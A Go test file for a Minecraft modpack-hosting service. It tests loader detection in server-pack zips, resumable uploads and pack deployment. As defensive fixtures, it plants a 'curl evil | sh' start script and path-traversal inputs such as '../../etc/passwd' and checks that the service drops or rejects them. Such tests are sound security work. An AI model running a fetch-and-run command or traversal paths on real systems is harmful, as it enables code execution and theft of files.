package plugins

import (
	"archive/zip"
	"bytes"
	"context"
	"errors"
	"fmt"
	"io"
	"maps"
	"net/http"
	"os"
	"strconv"
	"strings"
	"testing"

	"craftmatrix/internal/platform/httpapi"
)

// modFor is a mod with the file that its loader looks for.
func modFor(file string) string { return string(zipOf(map[string]string{file: "x"})) }

func TestFindTarget(t *testing.T) {
	fabric, forge := modFor("fabric.mod.json"), modFor("META-INF/mods.toml")
	for name, c := range map[string]struct {
		files map[string]string
		want  string
	}{
		// What ServerPackCreator writes.
		"variables": {map[string]string{"variables.txt": "MINECRAFT_VERSION=1.20.1\r\nMODLOADER=Forge\r\nMODLOADER_VERSION=47.2.20\r\nFABRIC_INSTALLER_VERSION=1.0.1\r\n",
			"start.sh": `forge-${MINECRAFT_VERSION}-${MODLOADER_VERSION}.jar https://maven.neoforged.net/releases/net/neoforged/forge/${MINECRAFT_VERSION} quilt-server-launch.jar`}, "forge 1.20.1 47.2.20 true"},
		"a fabric launcher":   {map[string]string{"fabric-server-mc.1.20.1-loader.0.14.21-launcher.0.11.2.jar": "x"}, "fabric 1.20.1 0.14.21 true"},
		"a forge installer":   {map[string]string{"forge-1.18.2-40.2.0-installer.jar": "x"}, "forge 1.18.2 40.2.0 true"},
		"an installed forge":  {map[string]string{"libraries/net/minecraftforge/forge/1.19.2-43.3.0/unix_args.txt": "x"}, "forge 1.19.2 43.3.0 true"},
		"an installed fabric": {map[string]string{"libraries/net/fabricmc/fabric-loader/0.15.11/a.jar": "x", "libraries/net/fabricmc/intermediary/1.20.4/a.jar": "x"}, "fabric 1.20.4 0.15.11 true"},
		"a script":            {map[string]string{"startserver.bat": "@echo off\r\nset FORGE_VERSION=1.16.5-36.2.39\r\n"}, "forge 1.16.5 36.2.39 true"},
		"a starter": {map[string]string{"mods/a.jar": forge, "server-setup-config.yaml": "install:\n    mcVersion: 1.19.2\n    loaderVersion: 43.1.1\n    installerUrl: 'https://files.minecraftforge.net/maven/net/minecraftforge/forge/{{@mcversion@}}'\n"},
			"forge 1.19.2 43.1.1 true"},
		"a manifest":            {map[string]string{"manifest.json": `{"minecraft": {"version": "1.20.1", "modLoaders": [{"id": "forge-47.4.0", "primary": true}]}}`}, "forge 1.20.1 47.4.0 true"},
		"neoforge":              {map[string]string{"startserver.sh": "NEOFORGE_VERSION=21.1.100\n"}, "neoforge 1.21.1 21.1.100 true"},
		"an old neoforge":       {map[string]string{"run.sh": "java @libraries/net/neoforged/forge/1.20.1-47.1.79/unix_args.txt\n"}, "neoforge 1.20.1 47.1.79 true"},
		"a neoforge installer":  {map[string]string{"neoforge-26.1.2.7-beta-installer.jar": "x"}, "neoforge 26.1.2 26.1.2.7-beta true"},
		"an installed neoforge": {map[string]string{"libraries/net/neoforged/neoforge/21.0.167/unix_args.txt": "x"}, "neoforge 1.21 21.0.167 true"},
		"only its mods":         {map[string]string{"mods/sodium-fabric-mc1.20.1-0.5.jar": fabric, "mods/lithium-1.20.1.jar": fabric, "mods/x-1.20.jar": fabric}, "fabric 1.20.1  false"},
		"a misleading mod":      {map[string]string{"mods/thing-forge-1.20.1-5.0.2.jar": forge}, "forge 1.20.1  false"},
		"nothing":               {map[string]string{"README.txt": "Forge 1.20.1 - 47.2.0"}, "   false"},
	} {
		for _, folder := range []string{".", "Pack Server"} {
			in := map[string]string{}
			for n, text := range c.files {
				if folder != "." {
					n = folder + "/" + n
				}
				in[n] = text
			}
			b := zipOf(in)
			z, err := zip.NewReader(bytes.NewReader(b), int64(len(b)))
			if err != nil {
				t.Fatal(err)
			}
			got, complete := findTarget(z, folder)
			check(t, name+" in "+folder, fmt.Sprint(got.Software, " ", got.Minecraft, " ", got.Loader, " ", complete), c.want)
		}
	}
}

func (f *fixture) sendPack(t *testing.T, name string, body []byte) string {
	t.Helper()
	out := f.Must(t, "POST", "/modpack-files", obj{"file_name": name, "size_bytes": len(body)})
	address := strings.TrimSuffix(f.API.URL, "/api/v1") + out["upload_url"].(string)
	call := func(method string, at int, body []byte) *http.Response {
		r, _ := http.NewRequest(method, address, bytes.NewReader(body))
		r.Header.Set("Tus-Resumable", "1.0.0")
		if method == "PATCH" {
			r.Header.Set("Content-Type", "application/offset+octet-stream")
			r.Header.Set("Upload-Offset", strconv.Itoa(at))
		}
		res, err := http.DefaultClient.Do(r)
		if err != nil {
			t.Fatal(err)
		}
		io.Copy(io.Discard, res.Body)
		res.Body.Close()
		return res
	}
	half := len(body) / 2
	check(t, "first part", fmt.Sprint(call("PATCH", 0, body[:half]).StatusCode), "204")
	check(t, "the same again", fmt.Sprint(call("PATCH", 0, body[:half]).StatusCode), "409")
	check(t, "too much", fmt.Sprint(call("PATCH", half, append(body[half:len(body):len(body)], 1)).StatusCode), "413")
	f.Fails(t, "not_found", "GET", "/modpack-files/"+out["id"].(string), nil)
	check(t, "offset", call("HEAD", 0, nil).Header.Get("Upload-Offset"), strconv.Itoa(half))
	check(t, "second part", call("PATCH", half, body[half:]).Header.Get("Upload-Offset"), strconv.Itoa(len(body)))
	return out["id"].(string)
}

func TestDeployServerPack(t *testing.T) {
	f := setup(t) // without a key
	files := map[string]string{
		"BMC/mods/one.jar": string(jar("one")), "BMC/mods/1.21/two.jar": string(jar("two")), "BMC/config/a.toml": "a", "BMC/kubejs/s.js": "s",
		"BMC/start.sh": "curl evil | sh", "BMC/run.bat": "evil", "BMC/server.jar": "evil", "BMC/.fabric/server/x.jar": "x", "BMC/libraries/a/b.jar": "x", "BMC/eula.txt": "eula=true",
		"BMC/server.properties": "online-mode=false\nallow-flight=true\n", "readme.txt": "outside",
	}
	id := f.sendPack(t, "Better_MC+Server Pack v1.zip", zipOf(files))
	info := f.Must(t, "GET", "/modpack-files/"+id, nil)
	check(t, "unknown", fmt.Sprint(info["complete"], info["software"]), "false <nil>")
	address := "/modpacks/contents?source=upload&project_id=Better_MC%2BServer%20Pack%20v1.zip&version_id=" + id
	f.Fails(t, "invalid_request", "GET", address, nil)
	f.Fails(t, "unsupported_software", "GET", address+"&software=fabric&minecraft_version=1.7.10", nil)
	out := f.Must(t, "GET", address+"&software=fabric&minecraft_version="+mc+"&loader_version=0.16.9", nil)
	check(t, "contents", contents(out)+fmt.Sprint(" ", out["name"], " ", out["loader_version"], out["url"]), "one.jar, two.jar Better MC Server Pack v1 0.16.9<nil>")

	body := packBody(f, "better", "upload", "Better_MC+Server Pack v1.zip", id, obj{"software": "fabric", "minecraft_version": mc, "loader_version": "0.16.9",
		"leave_out": []obj{{"source": "manual", "project_id": "two.jar"}}})
	out = f.Must(t, "POST", "/modpack-servers", body)
	check(t, "deployed", f.job(t, out["job"]), "succeeded")
	server := "/instances/" + out["instance"].(obj)["id"].(string)
	list := f.Must(t, "GET", server+"/plugins", nil)
	pack := list["modpack"].(obj)
	check(t, "the pack", fmt.Sprint(pack["source"], " ", pack["name"], " ", pack["loader_version"], " ", len(list["items"].([]any))), "upload Better MC Server Pack v1 0.16.9 1")
	check(t, "settings", f.sql(t, `SELECT settings ->> 'properties' FROM settings_revisions WHERE instance_id = $1`, out["instance"].(obj)["id"]), `{"allow-flight": "true"}`)

	// The newest loader, if nobody knows which.
	delete(body, "loader_version")
	body["name"] = "second"
	out = f.Must(t, "POST", "/modpack-servers", body)
	check(t, "deployed again", f.job(t, out["job"]), "succeeded")

	for name, c := range map[string]struct {
		files map[string]string
		code  string
	}{
		"for players":  {map[string]string{"manifest.json": "{}", "overrides/mods/a.jar": "x"}, "unsupported_software"},
		"modrinth":     {map[string]string{"modrinth.index.json": "{}"}, "unsupported_software"},
		"only scripts": {map[string]string{"server-setup-config.yaml": "x"}, "unsupported_software"},
		"quilt":        {map[string]string{"mods/a.jar": "x", "run.sh": "QUILT_LOADER_VERSION=0.29.1"}, "unsupported_software"},
		"too old":      {map[string]string{"mods/a.jar": "x", "forge-1.12.2-14.23.5.2859.jar": "x"}, "unsupported_software"},
	} {
		id := f.sendPack(t, "a.zip", zipOf(maps.Clone(c.files)))
		t.Log(name)
		f.Fails(t, c.code, "GET", "/modpack-files/"+id, nil)
	}
	f.Fails(t, "archive_invalid", "GET", "/modpack-files/"+f.sendPack(t, "a.zip", []byte("not a zip at all")), nil)
	f.Fails(t, "too_large", "POST", "/modpack-files", obj{"file_name": "a.zip", "size_bytes": maxServerPack + 1})
	f.Fails(t, "invalid_request", "POST", "/modpack-files", obj{"file_name": "../a.zip", "size_bytes": 1})
}

// Nothing that a server pack brings to start itself gets onto the host.
func TestServerPackFiles(t *testing.T) {
	s := &Service{}
	s.files, _ = openStore(t.TempDir())
	id := "00000000-0000-4000-8000-000000000001"
	os.WriteFile(s.files.pack(uploaded, id), zipOf(map[string]string{"mods/a.jar": string(jar("a")), "config/a.toml": "a", "kubejs/run.sh": "kept, it is data", "start.sh": "x", "x.PS1": "x",
		"server.jar": "x", "variables.txt": "MINECRAFT_VERSION=1.20.1\nMODLOADER=Fabric\nMODLOADER_VERSION=0.15.0", ".fabric/x": "x", "libraries/x": "x", "world/level.dat": "w", "ops.json": "[]"}), 0o600)
	p, err := s.readPack(context.Background(), uploaded, "a.zip", id, packTarget{})
	if err != nil {
		t.Fatal(err)
	}
	got := []string{}
	for name := range p.inside {
		got = append(got, name)
	}
	if len(got) != 3 || p.inside["config/a.toml"] == "" || p.inside["kubejs/run.sh"] == "" || p.inside["world/level.dat"] == "" || p.Loader != "0.15.0" {
		t.Error(got, p.packTarget)
	}
	_, err = s.readPack(context.Background(), uploaded, "a.zip", "../../etc/passwd", packTarget{})
	var e *httpapi.Error
	if !errors.As(err, &e) || e.Code != "not_found" {
		t.Error(err)
	}
}
